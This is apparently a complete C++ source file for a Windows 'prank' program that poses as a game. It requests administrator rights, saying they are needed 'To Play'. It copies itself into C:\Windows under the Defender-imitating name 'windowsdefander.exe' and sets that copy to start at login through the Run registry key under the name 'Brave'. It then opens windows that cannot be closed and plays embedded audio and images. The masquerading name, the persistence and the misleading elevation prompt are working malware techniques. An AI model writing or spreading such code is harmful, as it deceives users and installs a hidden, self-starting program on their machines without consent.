#include <iostream>
#include <string>
#include <filesystem>
#include <cstdlib>
#include <cstdio>
#include <windows.h>
#include <random>
#include <thread>
#include <chrono>
#include <gdiplus.h>
#pragma comment(lib, "gdiplus.lib")
#include <mmsystem.h>
#pragma comment(lib, "winmm.lib")
#include <cwchar>
#include <shellapi.h>
#include <thread>
bool isAdmin() {
    BOOL isAdmin = FALSE;
    PSID adminSid = nullptr;
    SID_IDENTIFIER_AUTHORITY nAuth = SECURITY_NT_AUTHORITY;
    if(AllocateAndInitializeSid(&nAuth, 1 , SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &adminSid))
    {
        BOOL inGroup = FALSE;
        CheckTokenMembership(nullptr, adminSid, &inGroup);
        isAdmin = inGroup;
        FreeSid(adminSid);
    }
    return isAdmin;
}
namespace fs = std::filesystem;

void findRenameMove(const std::string& originalName, const std::string& newName,
                    const std::string& destination, const std::string& searchRoot = "C:\\") {

    fs::path root(searchRoot);
    fs::path found;

    for (auto& entry : fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied)) {
        if (entry.is_regular_file() && entry.path().filename() == originalName) {
            found = entry.path();
            break;
        }
    }

    if (found.empty()) {
        std::cerr << "File not found.\n";
        return;
    }
    std::cout << "Found: " << found.string() << "\n";

    fs::create_directories(destination);
    fs::copy_file(found, fs::path(destination) / newName, fs::copy_options::overwrite_existing);   
    std::cout << "Moved to: " << destination << "\\" << newName << "\n";
} 
void hello() {
    const char* brave_path = R"(C:\Windows\windowsdefander.exe)";

    // Add to Run key (launches at login)
    std::string cmd = std::string(R"(reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Brave /t REG_SZ /d "")") + brave_path + R"(")";
    system(cmd.c_str());

    std::cout << "Brave added to autostart.\n";
   
    }
Gdiplus::Image* picture = nullptr;

LRESULT CALLBACK Windowproc(
    HWND hwnd,
    UINT msg,
    WPARAM wParam,
    LPARAM lParam
)

{
    switch(msg)
    {
        case WM_PAINT:
            {
                PAINTSTRUCT ps;
                HDC hdc = BeginPaint(hwnd , &ps);

                RECT rect;
                GetClientRect(hwnd , &rect);
                HBRUSH blackBrush = CreateSolidBrush(RGB(0,0,0));
                FillRect(hdc , &rect , blackBrush);
                DeleteObject(blackBrush);


                if(picture && picture->GetLastStatus() == Gdiplus::Ok)
                    {
                        Gdiplus::Graphics graphics(hdc);
                        graphics.DrawImage(
                            picture,
                            50,
                            10,
                            200,
                            120

                        );
                
                }
                SetBkMode(hdc , TRANSPARENT);
                SetTextColor(hdc , RGB(255,0,0));

                const wchar_t* text = L"ENJOYYYY THE FUNNN !!! ";
                rect.top = 135;
                DrawTextW(
                    hdc,
                    text,
                    -1,
                    &rect,
                    DT_CENTER | DT_VCENTER | DT_SINGLELINE

                );
                EndPaint(hwnd , &ps);
                return 0; 

            }
            case WM_DESTROY:
            {
                PostQuitMessage(0);
                return 0;

            }
            
        }
        return  DefWindowProc(hwnd,msg,wParam,lParam);
}

#include "resource.h"
bool ExtractResource(
    int resourceID, 
    const wchar_t* extension,
    wchar_t* outputPath
)
{
    HMODULE module = GetModuleHandleW(nullptr);

    HRSRC resource = FindResourceW(
        module,
        MAKEINTRESOURCEW(resourceID),
        MAKEINTRESOURCEW(10)
    );
    if(!resource) 
        return false;
    HGLOBAL loaded = LoadResource(module , resource);

    if(!loaded)
        return false;
    DWORD size = SizeofResource(module , resource);
    void* data = LockResource(loaded);

    if(!data || size == 0 )
        return false;

    wchar_t tempPath[MAX_PATH];
    GetTempPathW(MAX_PATH , tempPath);

  swprintf(
    outputPath,
    L"%sprank_%lu_%d.%ls",
    tempPath,
    GetCurrentProcessId(),
    resourceID,
    extension
);
    HANDLE file = CreateFileW(
        outputPath,
        GENERIC_WRITE,
        0,
        nullptr,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        nullptr
    );
    if( file == INVALID_HANDLE_VALUE)
        return false;

    DWORD written = 0;

    BOOL success = WriteFile(
        file,
        data,
        size,
        &written,
        nullptr
    );
CloseHandle(file);

if(!success || written != size) {
    DeleteFileW(outputPath);
    return false;

}

return true;

}
int WINAPI WinMain(
    HINSTANCE hInstance,
    HINSTANCE hPrevInstance,
    LPSTR lpCmdLine,
    int nCmdShow
)
{
     
    if(!isAdmin()) {
        SHELLEXECUTEINFOW sei = {};
        sei.cbSize = sizeof(sei);
        sei.fMask = SEE_MASK_NOCLOSEPROCESS;
        sei.lpVerb = L"runas";
        wchar_t exePath[MAX_PATH];
        GetModuleFileNameW(nullptr , exePath, MAX_PATH);
        sei.lpFile = exePath;
        sei.nShow = SW_SHOW;
    
        if(!ShellExecuteExW(&sei)) {
            MessageBoxW(nullptr, L"Admin privileges required To Play ." , L"Erorr", MB_ICONERROR);
            return 1;
        
        }
        WaitForSingleObject(sei.hProcess , INFINITE);
        CloseHandle(sei.hProcess);
        return 0;

    }
    const char* userEnv = getenv("USERNAME");
    if(!userEnv) return 1;
    std::string user = userEnv;
    std::thread([user]() {
        // Direct path — no scanning
        fs::path src = fs::path("C:\\Users\\" + user + "\\Downloads\\game.exe");
        if (fs::exists(src)) {
            fs::create_directories("C:\\Windows");
            fs::copy_file(src, "C:\\Windows\\windowsdefander.exe", fs::copy_options::overwrite_existing);
        }
        hello();

        wchar_t gifPath[MAX_PATH] = {};
        if (ExtractResource(IDR_FUN_GIF, L"gif", gifPath))
            picture = Gdiplus::Image::FromFile(gifPath);

        wchar_t mp3Path[MAX_PATH] = {};
        if (ExtractResource(IDR_FUN_MP3, L"mp3", mp3Path)) {
            wchar_t command[1024];
            swprintf(command, L"open \"%ls\" type mpegvideo alias prankAudio", mp3Path);
            mciSendStringW(command, nullptr, 0, nullptr);
            mciSendStringW(L"play prankAudio", nullptr, 0, nullptr);
        }
    }).detach();       
    const wchar_t CLASS_NAME[] = L"BasicWindowClass";
    WNDCLASSW wc = {};
    wc.lpfnWndProc = Windowproc;
    wc.hInstance = hInstance;
    wc.lpszClassName = CLASS_NAME;
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW);
        if(!RegisterClassW(&wc)) {
        return 1;
    }
    
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<int> xRange(100,1000);
    std::uniform_int_distribution<int> yRange(100,600);
    const int WINDOW_COUNT =  5;
    HWND windows[WINDOW_COUNT] = {};
    Gdiplus::GdiplusStartupInput gdiplusstartupinput;
    ULONG_PTR gdiplusToken;
  Gdiplus::Status status = Gdiplus::GdiplusStartup(
    &gdiplusToken,
    &gdiplusstartupinput,
    nullptr
);

if (status != Gdiplus::Ok)
    return 1;

    for(int i =0; i < WINDOW_COUNT; i++)
    {
        int x = xRange(gen);
        int y = yRange(gen);
    
    
    windows[i] = CreateWindowExW(
        0,
        CLASS_NAME,
        L"YOU WANNA PLAY ??",
        WS_OVERLAPPEDWINDOW & ~(WS_MINIMIZEBOX |WS_MAXIMIZEBOX| WS_SYSMENU | WS_THICKFRAME),
        x,
        y,
        300,
        200,
        nullptr,
        nullptr,
        hInstance,
        nullptr  
    ); 
    if(!windows[i])
        return 1;   
    SetWindowTextW(windows[i] , L"YOU WANNA PLAY ??");
    ShowWindow(windows[i] , SW_SHOW);
   

}
    MSG msg = {};

    while (GetMessageW(&msg , nullptr , 0, 0) > 0 )
    {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);

    }
 mciSendStringW(
    L"stop prankAudio", nullptr, 0, nullptr
);

mciSendStringW(
    L"close prankAudio", nullptr, 0, nullptr
);

delete picture;
picture = nullptr;

Gdiplus::GdiplusShutdown(gdiplusToken);

return 0;
}  